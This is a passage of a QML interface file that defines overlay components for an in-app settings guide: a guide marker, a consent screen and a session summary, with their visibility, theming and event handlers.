      objectName: "guideMark"
      anchors.fill: parent
      z: 51
      visible: root.opened && root.guideShown && root.mode === "settings"
      view: root.guideView
      stopKey: root.guideShown ? "guide:" + root.guideSeq : ""
      onVisibleChanged: if (!visible && root.opened) card.forceActiveFocus()
      targets: root.guideItems
      lane: card
      note: root.guideNote
      foreground: root.foreground
      background: root.background
      accent: root.accent
      urgent: root.urgent
      borderSpec: root.borderSpec
      fontFamily: root.fontFamily
      onEnd: root.guideHide()
      onEndGuide: root.guideCommand("end")
      onOfferApply: root.guideApply()
      onOfferDismiss: root.guideDismiss()
      onLost: if (!guideTimer.running) { root.guideTries = 0; guideTimer.restart() }
    }
    // W5: before it starts (mockup A1) and after it ends (A5).
    GuideConsent {
      id: guideConsent
      parent: scene
      objectName: "guideConsent"
      anchors.fill: parent
      z: 52
      visible: root.opened && root.guideConsentShown && root.mode === "settings"
      program: String(root.vGuide.program || "")
      foreground: root.foreground
      background: root.background
      accent: root.accent
      fontFamily: root.fontFamily
      onStart: root.guideStart()
      onCancel: { root.guideConsentShown = false; card.forceActiveFocus() }
    }
    GuideSummary {
      id: guideSummary
      parent: scene
      objectName: "guideSummary"
      anchors.fill: parent
      z: 52
      visible: root.opened && root.guideSummaryShown && root.mode === "settings"
      program: root.guideSession ? root.guideSession.program : ""
      minutes: root.guideSession ? root.guideSession.minutes : 0
      rows: root.guideRows
      lines: root.guideLines
      chatSaved: !!(root.guideSession && root.guideSession.chat_saved)
      foreground: root.foreground
      background: root.background
      accent: root.accent
      fontFamily: root.fontFamily
      onTour: { root.guideSummaryShown = false; root.startTour("welcome") }
      onOpenChat: { root.guideSummaryShown = false; root.goTo("chats", "") }
      onDone: { root.guideSummaryShown = false; card.forceActiveFocus() }
    }
  }
}
